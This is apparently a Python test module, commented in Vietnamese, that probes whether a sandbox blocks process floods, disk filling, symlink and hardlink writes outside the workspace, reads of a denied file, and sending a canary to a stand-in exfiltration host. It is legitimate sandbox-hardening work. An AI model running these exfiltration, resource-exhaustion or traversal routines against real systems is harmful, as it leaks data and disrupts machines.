"""Các probe kiểm tra sandbox (phần 4).

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
from pathlib import Path
import stat
import subprocess
import sys
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:                                 # EAGAIN: Resource temporarily unavailable
        print(f"fork_bomb: {e}", file=sys.stderr)
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            print(f"disk_fill: {e}", file=sys.stderr)
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(name: str, make_link, link: str) -> str:
    """Ghi xuyên symlink/hardlink tới OUTSIDE; chỉ tính blocked khi đích và workspace đều tồn tại."""
    if not os.path.exists(OUTSIDE):
        msg = f"{name}: OUTSIDE không tồn tại ({OUTSIDE})"
        print(msg, file=sys.stderr)
        return f"error: {msg}"
    if not os.path.isdir(WORKSPACE):
        msg = f"{name}: WORKSPACE không tồn tại ({WORKSPACE})"
        print(msg, file=sys.stderr)
        return f"error: {msg}"
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError as e:
        print(f"{name}: {e}", file=sys.stderr)
        if e.errno in (errno.EACCES, errno.EPERM, errno.EROFS, errno.EXDEV, errno.ELOOP):
            return "blocked"
        return f"error: {e}"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through("symlink_traversal", os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through("hard_link", os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except OSError as e:
        print(f"exfiltration: {e}", file=sys.stderr)
        return "blocked"


def read_control_probe() -> str:
    """Kiểm tra denyRead bằng cách đọc tối đa một byte của file mẫu."""
    fixture = Path(__file__).resolve().parents[1] / "lab/fixtures/read-control.txt"
    try:
        with fixture.open("rb", buffering=0) as file:
            value = file.read(1)
            metadata = os.fstat(file.fileno())
    except OSError as exc:
        print(f"read_control: {exc}", file=sys.stderr)
        if exc.errno in {errno.EACCES, errno.EPERM}:
            return "blocked"
        return f"error: {exc}"
    if value == b"L":
        print("read_control: đọc được byte mẫu", file=sys.stderr)
        return "LEAKED"
    if value == b"" and stat.S_ISCHR(metadata.st_mode):
        try:
            null_device = os.stat(os.devnull)
        except OSError as exc:
            return f"error: {exc}"
        if metadata.st_rdev == null_device.st_rdev:
            print("read_control: file bị che bởi /dev/null, read(1) trả EOF", file=sys.stderr)
            return "blocked"
    return "error: file mẫu khác nội dung dự kiến"
